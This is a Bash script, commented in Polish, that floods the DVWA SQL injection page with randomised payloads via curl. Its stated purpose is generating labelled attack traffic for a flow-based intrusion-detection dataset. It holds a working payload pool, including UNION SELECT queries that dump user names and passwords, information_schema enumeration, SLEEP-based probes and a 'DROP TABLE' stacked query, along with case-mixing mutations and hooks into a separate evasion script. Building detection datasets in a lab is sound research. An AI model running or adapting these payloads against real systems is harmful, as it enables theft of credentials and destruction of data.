#!/usr/bin/env bash
#
# Generator ruchu SQL Injection (klasa "Web Attack - Sql Injection") przeciw
# modułowi DVWA /vulnerabilities/sqli/. Zamiast sqlmap używamy curl-a.
#
# Dlaczego nie sqlmap: sqlmap trzyma jedno połączenie TCP (keep-alive) na całą
# sesję - CICFlowMeter widzi wtedy jeden przepływ zamiast dziesiątek, mimo ok. 90 żądań.
# curl z osobnym połączeniem na każde żądanie daje wzorzec ruchu (wiele przepływów),
# a o to chodzi: dane uczące, nie faktyczne wyciąganie bazy.
#
# Zróżnicowanie payloadów (wymóg eksperymentu): zamiast kilku trywialnych napisów
# losujemy z szerokiej puli technik i stosujemy losowe mutacje (styl komentarza,
# mieszana wielkość liter, odstępy /**/, formy kodowane: CHAR()/0x-hex).
# CICFlowMeter nie czyta treści HTTP, więc payload wpływa na cechy przepływu tylko
# przez długość żądania (bajty fwd) i długość odbicia w odpowiedzi (bajty bwd) -
# różne długości dają szerszy, bardziej realistyczny rozkład cech bajtowych w klasie ataku.
#
# Użycie: bash sqli_flood.sh <IP_OFIARY> "<COOKIE_DVWA>" [LICZBA_RUND]
set -uo pipefail

TARGET="${1:?Podaj IP ofiary}"
COOKIE="${2:-security=low; PHPSESSID=CHANGEME}"
ROUNDS="${3:-15}"
BASE="http://$TARGET/vulnerabilities/sqli/"
DELAY="${DELAY:-0}"
pause() { [ "$DELAY" = "0" ] || sleep "$(awk -v d="$DELAY" -v r="$RANDOM" 'BEGIN{print d*(0.5+r/32767)}')"; }
pick() { local a=("$@"); echo "${a[RANDOM % ${#a[@]}]}"; }
source "$(dirname "$0")/evasion.sh"

PAYLOADS=(
  "1' OR '1'='1"
  "1' OR 1=1"
  "1' OR 'a'='a"
  "' OR ''='"
  "1') OR ('1'='1"
  "1' AND 1=1"
  "1' AND 1=2"
  "1' ORDER BY 1"
  "1' ORDER BY 2"
  "1' ORDER BY 3"
  "1' GROUP BY 2"
  "1' UNION SELECT null,version()"
  "1' UNION SELECT null,database()"
  "1' UNION SELECT user(),@@version"
  "1' UNION SELECT null,current_user()"
  "1' UNION SELECT user,password FROM users"
  "1' UNION SELECT table_name,column_name FROM information_schema.columns"
  "1' UNION SELECT null,group_concat(table_name) FROM information_schema.tables"
  "-1' UNION SELECT 1,concat(user,0x3a,password) FROM users"
  "1' UNION SELECT null,CHAR(97,98,99)"
  "1' UNION SELECT null,0x61646d696e"
  "1' AND 1=1 AND 'x'=CONCAT('x','')"
  "1'/**/OR/**/1=1"
  "1'%0aOR%0a1=1"
  "1' AND SUBSTRING(version(),1,1)=5"
  "1' AND (SELECT 1 FROM users LIMIT 1)=1"
  "1' OR SLEEP(0)"
  "1' AND IF(1=1,SLEEP(0),0)"
  "1' RLIKE SLEEP(0)"
  "1'; SELECT 1"
  "1'; DROP TABLE x"
)

COMMENTS=("-- -" "#" "-- " "")

if [ "$SHORT" = "1" ]; then
  PAYLOADS=("'" "1'#" "1' or 1#" "1'-- -" "1 or 1=1" "'||1#" "1'and 0#" "1' or'1" "2'#" "1'=0#")
  COMMENTS=("")
fi

mutate() {
  local p="$1"
  p="$p $(pick "${COMMENTS[@]}")"
  if (( RANDOM % 3 == 0 )); then
    p="$(echo "$p" | sed -E 's/UNION/UnIoN/; s/SELECT/sElEcT/; s/OR/oR/')"
  fi
  echo "$p"
}

echo "[SQLI] Wysylam payloady na $BASE (${ROUNDS} rund, pula ${#PAYLOADS[@]} payloadow, losowo)"
n=0
LOOP="${LOOP:-0}"
while :; do
  for _ in $(seq 1 "$ROUNDS"); do
    p="$(mutate "$(pick "${PAYLOADS[@]}")")"
    curl -s -G "$BASE" \
      --data-urlencode "id=$p" \
      --data-urlencode "Submit=Submit" \
      -H "Cookie: $COOKIE" >/dev/null
    n=$((n+1)); ev_camo "$TARGET" "$COOKIE"; ev_pause
  done
  [ "$LOOP" = "1" ] || break
done
echo "[SQLI] Wyslano $n zadan SQLi."
